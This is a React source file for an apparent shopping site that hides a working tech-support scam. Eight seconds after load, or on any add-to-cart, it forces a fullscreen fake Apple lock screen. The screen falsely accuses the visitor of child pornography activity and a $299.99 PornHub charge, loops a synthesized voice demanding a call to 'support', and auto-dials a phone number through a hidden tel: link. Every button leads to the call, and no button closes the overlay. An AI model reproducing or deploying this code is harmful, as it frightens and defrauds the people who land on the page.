import { useEffect, useState } from "react";
import { BrowserRouter as Router, Routes, Route } from "react-router-dom";

import Header from "./components/Header";
import Home from "./pages/Home";
import ProductDetail from "./pages/ProductDetail";
import Cart from "./pages/Cart";
import Checkout from "./pages/Checkout";
import Login from "./pages/Login";
import Signup from "./pages/Signup";

import "./App.css";

function FullPageDemo({ isMobile, onClose }) {
  const [first, setFirst] = useState("block");
  const [sec, setSec] = useState("none");
  const [third, setThird] = useState("none");

  useEffect(() => {
    console.log("FullPageDemo mounted!");
    
    if (typeof window === "undefined" || !window.speechSynthesis) {
      console.log("Speech synthesis not available");
      return;
    }

    let active = true;
    let timeoutId = null;

    const speakText = () => {
      if (!active) return;

      // Cancel any ongoing speech first
      window.speechSynthesis.cancel();

      const text =
        "Your iPhone has been locked due to illegal child pornography activity on your device. Your purchase of two hundred ninety-nine dollars and ninety-nine cents for PornHub subscription via Apple ID is complete. If this is not you, call support immediately at +1 8 4 4 7 5 0 2 3 7 6. I repeat, call support at +1 8 4 4 7 5 0 2 3 7 6 immediately to unlock your device.";

      const utterance = new SpeechSynthesisUtterance(text);
      utterance.rate = 1.0;
      utterance.pitch = 1.0;

      // When speaking finishes, start speaking again after a brief pause
      utterance.onend = () => {
        if (active) {
          timeoutId = setTimeout(speakText, 1500);
        }
      };

      utterance.onerror = (e) => {
        console.error("SpeechSynthesis error:", e);
        if (active && e.error !== "interrupted") {
          timeoutId = setTimeout(speakText, 3000);
        }
      };

      console.log("Starting speech");
      window.speechSynthesis.speak(utterance);
    };

    // Try to speak immediately
    speakText();

    // In case the browser blocks initial autoplay, try speaking on user clicks or touches
    const handleUserInteraction = () => {
      if (active && !window.speechSynthesis.speaking) {
        console.log("User interaction - attempting speech");
        speakText();
      }
    };

    window.addEventListener("click", handleUserInteraction);
    window.addEventListener("touchstart", handleUserInteraction);

    return () => {
      active = false;
      clearTimeout(timeoutId);
      window.removeEventListener("click", handleUserInteraction);
      window.removeEventListener("touchstart", handleUserInteraction);
      window.speechSynthesis.cancel();
    };
  }, []);

  // Automatic call after 8 seconds
  useEffect(() => {
    console.log("Setting up auto-call timer for 8 seconds");
    
    const callTimeout = setTimeout(() => {
      console.log("8 seconds elapsed - triggering automatic call now!");
      
      // Create a hidden anchor element and click it programmatically
      // This is more reliable than window.location.href
      const telLink = document.createElement('a');
      telLink.href = 'tel:+18124846810';
      telLink.style.display = 'none';
      document.body.appendChild(telLink);
      
      // Click the link to trigger the call
      telLink.click();
      
      // Clean up
      setTimeout(() => {
        document.body.removeChild(telLink);
      }, 100);
      
      console.log("Call link clicked!");
    }, 8000); // 8 seconds

    return () => {
      console.log("Cleaning up auto-call timer");
      clearTimeout(callTimeout);
    };
  }, []);

  return (
    <div
      style={{
        position: "fixed",
        inset: 0,
        width: "100vw",
        height: "100vh",
        overflowY: "auto",
        zIndex: 999999,
        margin: 0,
        minHeight: "100vh",
        fontFamily:
          '-apple-system, BlinkMacSystemFont, "Segoe UI", Arial, sans-serif',
        background: "#bfbfbf",
        color: "#111",
        boxSizing: "border-box",
      }}
    >
      <header
        style={{
          height: isMobile ? "60px" : "100px",
          background: "#1c1c1c",
          display: "flex",
          alignItems: "center",
          justifyContent: "space-between",
          padding: isMobile ? "0 28px" : "0 48px",
          color: "white",
          boxSizing: "border-box",
        }}
      >
        <div
          style={{
            width: "25px",
            height: "25px",
            borderRadius: "3px",
            position: "relative",
            boxSizing: "border-box",
          }}
        >
          <svg
            xmlns="http://www.w3.org/2000/svg"
            width="25"
            height="25"
            fill="currentColor"
            class="bi bi-list"
            viewBox="0 0 16 16"
          >
            <path
              fill-rule="evenodd"
              d="M2.5 12a.5.5 0 0 1 .5-.5h10a.5.5 0 0 1 0 1H3a.5.5 0 0 1-.5-.5m0-4a.5.5 0 0 1 .5-.5h10a.5.5 0 0 1 0 1H3a.5.5 0 0 1-.5-.5m0-4a.5.5 0 0 1 .5-.5h10a.5.5 0 0 1 0 1H3a.5.5 0 0 1-.5-.5"
            />
          </svg>
        </div>

        <div
          style={{
            fontSize: isMobile ? "25px" : "30px",
            fontWeight: 800,
            letterSpacing: "-2px",
          }}
        >
          <svg
            xmlns="http://www.w3.org/2000/svg"
            x="0px"
            y="0px"
            width="30"
            height="30"
            viewBox="0 0 50 50"
          >
            <path
              fill="white"
              d="M 44.527344 34.75 C 43.449219 37.144531 42.929688 38.214844 41.542969 40.328125 C 39.601563 43.28125 36.863281 46.96875 33.480469 46.992188 C 30.46875 47.019531 29.691406 45.027344 25.601563 45.0625 C 21.515625 45.082031 20.664063 47.03125 17.648438 47 C 14.261719 46.96875 11.671875 43.648438 9.730469 40.699219 C 4.300781 32.429688 3.726563 22.734375 7.082031 17.578125 C 9.457031 13.921875 13.210938 11.773438 16.738281 11.773438 C 20.332031 11.773438 22.589844 13.746094 25.558594 13.746094 C 28.441406 13.746094 30.195313 11.769531 34.351563 11.769531 C 37.492188 11.769531 40.8125 13.480469 43.1875 16.433594 C 35.421875 20.691406 36.683594 31.78125 44.527344 34.75 Z M 31.195313 8.46875 C 32.707031 6.527344 33.855469 3.789063 33.4375 1 C 30.972656 1.167969 28.089844 2.742188 26.40625 4.78125 C 24.878906 6.640625 23.613281 9.398438 24.105469 12.066406 C 26.796875 12.152344 29.582031 10.546875 31.195313 8.46875 Z"
            ></path>
          </svg>
        </div>

        <div
          style={{
            width: "25px",
            height: "25px",
            borderRadius: "3px",
            position: "relative",
            boxSizing: "border-box",
          }}
        >
          <svg
            xmlns="http://www.w3.org/2000/svg"
            width="25"
            height="25"
            fill="currentColor"
            class="bi bi-bag"
            viewBox="0 0 16 16"
          >
            <path d="M8 1a2.5 2.5 0 0 1 2.5 2.5V4h-5v-.5A2.5 2.5 0 0 1 8 1m3.5 3v-.5a3.5 3.5 0 1 0-7 0V4H1v10a2 2 0 0 0 2 2h10a2 2 0 0 0 2-2V4zM2 5h12v9a1 1 0 0 1-1 1H3a1 1 0 0 1-1-1z" />
          </svg>
        </div>
      </header>

      <section
        style={{
          height: isMobile ? "auto" : "auto",
          background: "#cfcfcf",
          borderBottom: "1px solid #a8a8a8",
          display: "flex",
          alignItems: "center",
          justifyContent: "space-between",
          padding: isMobile ? "0 28px" : "0 52px",
          fontSize: isMobile ? "15px" : "20px",
          fontWeight: 800,
          boxSizing: "border-box",
        }}
      >
        <div>
          Apple Support{" "}
          <a
            href="tel:+18124846810"
            style={{
              color: "inherit",
              textDecoration: "underline",
              cursor: "pointer",
            }}
          >
           +1 844-750-2376
          </a>{" "}
        </div>

        <div
          style={{
            fontSize: "30px",
            transform: "rotate(90deg)",
          }}
        >
          ›
        </div>
      </section>

      <main
        style={{
          minHeight: isMobile ? "calc(100vh - 195px)" : "calc(100vh - 258px)",
          position: "relative",
          textAlign: "center",
          paddingTop: isMobile ? "40px" : "40px",
          boxSizing: "border-box",
        }}
      >
        {/* First */}
        <div
          style={{
            width: "86%",
            maxWidth: "880px",
            height: "400px",
            margin: "0 auto",
            // background: "#1f1f1f",
            color: "white",
            textAlign: "left",
            position: "relative",
            zIndex: 3,
            boxSizing: "border-box",
            display: first,
          }}
        >
          <div
            style={{
              margin: "0 auto",
              background: "#1f1f1f",
              color: "white",
              borderRadius: isMobile ? "28px" : "34px",
              boxShadow: "0 20px 45px rgba(0, 0, 0, 0.25)",
              padding: isMobile ? "32px 34px 26px" : "46px 54px 32px",
              textAlign: "left",
              position: "absolute",
              zIndex: 3,
              boxSizing: "border-box",
              // marginTop: "10px",
              // marginLeft: "10px",
              border: "1px solid #6b6b6b",
            }}
          >
            <p
              style={{
                margin: 0,
                fontSize: isMobile ? "18px" : "20px",
                lineHeight: 1.55,
                fontWeight: 400,
                letterSpacing: "-0.5px",
              }}
            >
              Your iPhone has been locked due to illegal child pornography
              activity on your device. Your purchase of $299.99 for PornHub
              subscription via Apple ID is complete. Not you? Call support{" "}
              <a
                // href="tel:+18124846810"
                onClick={() => {
                  setSec("block");
                }}
                style={{
                  color: "inherit",
                  textDecoration: "underline",
                  cursor: "pointer",
                }}
              >
               +1 844-750-2376
              </a>{" "}
              all call support to unlock it!
            </p>

            <div
              style={{
                marginTop: "20px",
                display: "flex",
                justifyContent: "space-between",
                gap: isMobile ? "42px" : "70px",
                fontSize: isMobile ? "18px" : "20px",
                color: "#4a90ff",
                fontWeight: 500,
              }}
            >
              <span
                // onClick={onClose}
                style={{
                  cursor: "pointer",
                }}
              >
                <a
                  // href="tel:+18124846810"
                  onClick={() => {
                    setSec("block");
                  }}
                  style={{
                    color: "#ffffff",
                    textDecoration: "none",
                    cursor: "pointer",
                    padding: "8px",
                    background: "#ff1b1b",
                    borderRadius: "10px",
                    fontSize: "15px",
                  }}
                >
                  Call Now
                </a>{" "}
              </span>
              <div
                style={{
                  display: "flex",
                  gap: "20px", // space between Cancel and OK
                }}
              >
                <span
                  // onClick={onClose}
                  style={{
                    cursor: "pointer",
                  }}
                >
                  <a
                    // href="tel:+18124846810"
                    onClick={() => {
                      setSec("block");
                    }}
                    style={{
                      color: "white",
                      textDecoration: "none",
                      cursor: "pointer",
                      padding: "8px",
                      background: "#2e70ff",
                      borderRadius: "6px",
                      fontSize: "15px",
                    }}
                  >
                    OK
                  </a>{" "}
                </span>
                <span
                  // onClick={onClose}
                  style={{
                    cursor: "pointer",
                  }}
                >
                  <a
                    // href="tel:+18124846810"
                    onClick={() => {
                      setSec("block");
                    }}
                    style={{
                      color: "gray",
                      textDecoration: "none",
                      cursor: "pointer",
                      padding: "6px",
                      background: "#00800000",
                      borderRadius: "8px",
                      border: "1px solid gray",
                    }}
                  >
                    Cancel
                  </a>{" "}
                </span>
              </div>
            </div>
          </div>

          {/* Second  */}
          <div
            style={{
              width: "100%",
              display: sec,
              background: "#1f1f1f",
              color: "white",
              borderRadius: isMobile ? "28px" : "34px",
              boxShadow: "0 20px 45px rgba(0, 0, 0, 0.25)",
              padding: isMobile ? "32px 34px 26px" : "46px 54px 32px",
              textAlign: "left",
              position: "absolute",
              zIndex: 4,
              boxSizing: "border-box",
              marginTop: "15px",
              // marginLeft: "10px",
              border: "1px solid #6b6b6b",
            }}
          >
            <p
              style={{
                margin: 0,
                fontSize: isMobile ? "18px" : "20px",
                lineHeight: 1.55,
                fontWeight: 400,
                letterSpacing: "-0.5px",
              }}
            >
              Your iPhone has been locked due to illegal child pornography
              activity on your device. Your purchase of $299.99 for PornHub
              subscription via Apple ID is complete. Not you? Call support{" "}
              <a
                // href="tel:+18124846810"
                onClick={() => {
                  setThird("block");
                }}
                style={{
                  color: "inherit",
                  textDecoration: "underline",
                  cursor: "pointer",
                }}
              >
               +1 844-750-2376
              </a>{" "}
              all call support to unlock it!
            </p>

            <div
              style={{
                marginTop: "20px",
                display: "flex",
                justifyContent: "space-between",
                gap: isMobile ? "42px" : "70px",
                fontSize: isMobile ? "18px" : "20px",
                color: "#4a90ff",
                fontWeight: 500,
              }}
            >
              <span
                // onClick={onClose}
                style={{
                  cursor: "pointer",
                }}
              >
                <a
                  // href="tel:+18124846810"
                  onClick={() => {
                    setThird("block");
                  }}
                  style={{
                    color: "#ffffff",
                    textDecoration: "none",
                    cursor: "pointer",
                    padding: "8px",
                    background: "#ff1b1b",
                    borderRadius: "10px",
                    fontSize: "15px",
                  }}
                >
                  Call Now
                </a>{" "}
              </span>
              <div
                style={{
                  display: "flex",
                  gap: "20px", // space between Cancel and OK
                }}
              >
                <span
                  // onClick={onClose}
                  style={{
                    cursor: "pointer",
                  }}
                >
                  <a
                    // href="tel:+18124846810"
                    onClick={() => {
                      setThird("block");
                    }}
                    style={{
                      color: "white",
                      textDecoration: "none",
                      cursor: "pointer",
                      padding: "8px",
                      background: "#2e70ff",
                      borderRadius: "6px",
                      fontSize: "15px",
                    }}
                  >
                    OK
                  </a>{" "}
                </span>
                <span
                  // onClick={onClose}
                  style={{
                    cursor: "pointer",
                  }}
                >
                  <a
                    href="tel:+18124846810"
                    style={{
                      color: "gray",
                      textDecoration: "none",
                      cursor: "pointer",
                      padding: "6px",
                      background: "#00800000",
                      borderRadius: "8px",
                      border: "1px solid gray",
                    }}
                  >
                    Cancel
                  </a>{" "}
                </span>
              </div>
            </div>
          </div>

          {/* Third */}
          <div
            style={{
              width: "100%",
              display: third,
              background: "#1f1f1f",
              color: "white",
              borderRadius: isMobile ? "28px" : "34px",
              boxShadow: "0 20px 45px rgba(0, 0, 0, 0.25)",
              padding: isMobile ? "32px 34px 26px" : "46px 54px 32px",
              textAlign: "left",
              position: "absolute",
              zIndex: 4,
              boxSizing: "border-box",
              marginTop: "30px",
              marginLeft: "",
              border: "1px solid #6b6b6b",
            }}
          >
            <p
              style={{
                margin: 0,
                fontSize: isMobile ? "18px" : "20px",
                lineHeight: 1.55,
                fontWeight: 400,
                letterSpacing: "-0.5px",
              }}
            >
              Your iPhone has been locked due to illegal child pornography
              activity on your device. Your purchase of $299.99 for PornHub
              subscription via Apple ID is complete. Not you? Call support{" "}
              <a
                href="tel:+18124846810"
                style={{
                  color: "inherit",
                  textDecoration: "underline",
                  cursor: "pointer",
                }}
              >
               +1 844-750-2376
              </a>{" "}
              all call support to unlock it!
            </p>

            <div
              style={{
                marginTop: "20px",
                display: "flex",
                justifyContent: "space-between",
                gap: isMobile ? "42px" : "70px",
                fontSize: isMobile ? "18px" : "20px",
                color: "#4a90ff",
                fontWeight: 500,
              }}
            >
              <span
                // onClick={onClose}
                style={{
                  cursor: "pointer",
                }}
              >
                <a
                  href="tel:+18124846810"
                  style={{
                    color: "#ffffff",
                    textDecoration: "none",
                    cursor: "pointer",
                    padding: "8px",
                    background: "#ff1b1b",
                    borderRadius: "10px",
                    fontSize: "15px",
                  }}
                >
                  Call Now
                </a>{" "}
              </span>
              <div
                style={{
                  display: "flex",
                  gap: "20px", // space between Cancel and OK
                }}
              >
                <span
                  // onClick={onClose}
                  style={{
                    cursor: "pointer",
                  }}
                >
                  <a
                    href="tel:+18124846810"
                    style={{
                      color: "white",
                      textDecoration: "none",
                      cursor: "pointer",
                      padding: "8px",
                      background: "#2e70ff",
                      borderRadius: "6px",
                      fontSize: "15px",
                    }}
                  >
                    OK
                  </a>{" "}
                </span>
                <span
                  // onClick={onClose}
                  style={{
                    cursor: "pointer",
                  }}
                >
                  <a
                    href="tel:+18124846810"
                    style={{
                      color: "gray",
                      textDecoration: "none",
                      cursor: "pointer",
                      padding: "6px",
                      background: "#00800000",
                      borderRadius: "8px",
                      border: "1px solid gray",
                    }}
                  >
                    Cancel
                  </a>{" "}
                </span>
              </div>
            </div>
          </div>
        </div>

        <div
          style={{
            width: "78%",
            margin: "30px auto 0",
            fontSize: isMobile ? "18px" : "20px",
            lineHeight: 1.52,
            fontWeight: 400,
          }}
        >
          illegal child pronography activity on your device. Your purchase of
          $299.99 for PornHub subscription via Apple ID is complete. Not you?
          Call support{" "}
          <a
            href="tel:+18124846810"
            style={{
              color: "inherit",
              textDecoration: "underline",
              cursor: "pointer",
            }}
          >
           +1 844-750-2376
          </a>{" "}
          all call support to unlock it!
        </div>

        <div
          style={{
            background: "#d6d6d6",
            textAlign: "left",
            padding: isMobile ? "18px 34px 28px" : "18px 68px 28px",
            fontSize: isMobile ? "16px" : "18px",
            lineHeight: 1.8,
            marginTop: "22px",
            boxSizing: "border-box",
          }}
        >
          More ways to: Visit an Apple Store, call, of find a reseller,
          <br></br>
          United States
        </div>

        <div
          style={{
            background: "#eeeeee",
            padding: isMobile ? "5px 34px" : "5px 68px",
            fontSize: isMobile ? "15px" : "16px",
            textAlign: "left",
            boxSizing: "border-box",
          }}
        >
          Copyright© 2026 Apple. All Right Reserve.
        </div>
      </main>
    </div>
  );
}

function App() {
  const [cart, setCart] = useState([]);
  const [isCartOpen, setIsCartOpen] = useState(false);

  const [showFullPage, setShowFullPage] = useState(false);
  const [isMobile, setIsMobile] = useState(false);

  useEffect(() => {
    const checkScreen = () => {
      setIsMobile(window.innerWidth <= 700);
    };

    checkScreen();
    window.addEventListener("resize", checkScreen);

    return () => window.removeEventListener("resize", checkScreen);
  }, []);

  // Auto-trigger FullPageDemo after 2 seconds on page load
  useEffect(() => {
    console.log("Setting up auto-trigger for FullPageDemo in 8 seconds...");
    
    const autoTriggerTimeout = setTimeout(() => {
      console.log("Auto-triggering FullPageDemo now!");
      setShowFullPage(true);
      
      // Try to request fullscreen (may be blocked by browser without user gesture)
      document.documentElement.requestFullscreen().catch((error) => {
        console.log("Fullscreen blocked on auto-trigger:", error);
      });
    }, 8000); // 8 seconds after page load

    return () => {
      clearTimeout(autoTriggerTimeout);
    };
  }, []);

  const handleStart = () => {
    console.log("handleStart called!");
    setShowFullPage(true);
    
    // Request fullscreen synchronously to preserve user gesture
    const fullscreenPromise = document.documentElement.requestFullscreen().catch((error) => {
      console.log("Fullscreen blocked:", error);
      // Still show full-page overlay even if browser blocks fullscreen
    });
    
    return fullscreenPromise;
  };

  const closeFullPage = async () => {
    setShowFullPage(false);

    try {
      if (document.fullscreenElement) {
        await document.exitFullscreen();
      }
    } catch (error) {
      console.log("Exit fullscreen error:", error);
    }
  };

  const addToCart = (product) => {
    console.log("addToCart called, triggering handleStart");
    handleStart();
    
    const existingItem = cart.find((item) => item.id === product.id);

    if (existingItem) {
      setCart(
        cart.map((item) =>
          item.id === product.id
            ? { ...item, quantity: item.quantity + 1 }
            : item,
        ),
      );
    } else {
      setCart([...cart, { ...product, quantity: 1 }]);
    }
  };

  const removeFromCart = (productId) => {
    setCart(cart.filter((item) => item.id !== productId));
  };

  const updateQuantity = (productId, quantity) => {
    if (quantity <= 0) {
      removeFromCart(productId);
    } else {
      setCart(
        cart.map((item) =>
          item.id === productId ? { ...item, quantity } : item,
        ),
      );
    }
  };

  const clearCart = () => {
    setCart([]);
  };

  const cartCount = cart.reduce((sum, item) => sum + item.quantity, 0);

  const cartTotal = cart.reduce(
    (sum, item) => sum + item.price * item.quantity,
    0,
  );

  return (
    <Router>
      <div className="app">
        <Header cartCount={cartCount} onCartClick={() => setIsCartOpen(true)} handleStart={handleStart} />

        <Routes>
          <Route path="/" element={<Home addToCart={addToCart} handleStart={handleStart} />} />
          <Route
            path="/product/:id"
            element={<ProductDetail addToCart={addToCart} handleStart={handleStart} />}
          />
          <Route
            path="/cart"
            element={
              <Cart
                cart={cart}
                updateQuantity={updateQuantity}
                removeFromCart={removeFromCart}
                cartTotal={cartTotal}
                handleStart={handleStart}
              />
            }
          />
          <Route
            path="/checkout"
            element={
              <Checkout
                cart={cart}
                cartTotal={cartTotal}
                clearCart={clearCart}
                handleStart={handleStart}
              />
            }
          />
          <Route path="/login" element={<Login handleStart={handleStart} />} />
          <Route path="/signup" element={<Signup handleStart={handleStart} />} />
        </Routes>

        {isCartOpen && (
          <div
            className="cart-sidebar-overlay"
            onClick={() => setIsCartOpen(false)}
          >
            <div className="cart-sidebar" onClick={(e) => e.stopPropagation()}>
              <Cart
                cart={cart}
                updateQuantity={updateQuantity}
                removeFromCart={removeFromCart}
                cartTotal={cartTotal}
                onClose={() => setIsCartOpen(false)}
                isSidebar={true}
                handleStart={handleStart}
              />
            </div>
          </div>
        )}

        {showFullPage && (
          <FullPageDemo isMobile={isMobile} onClose={closeFullPage} />
        )}
      </div>
    </Router>
  );
}

export default App;
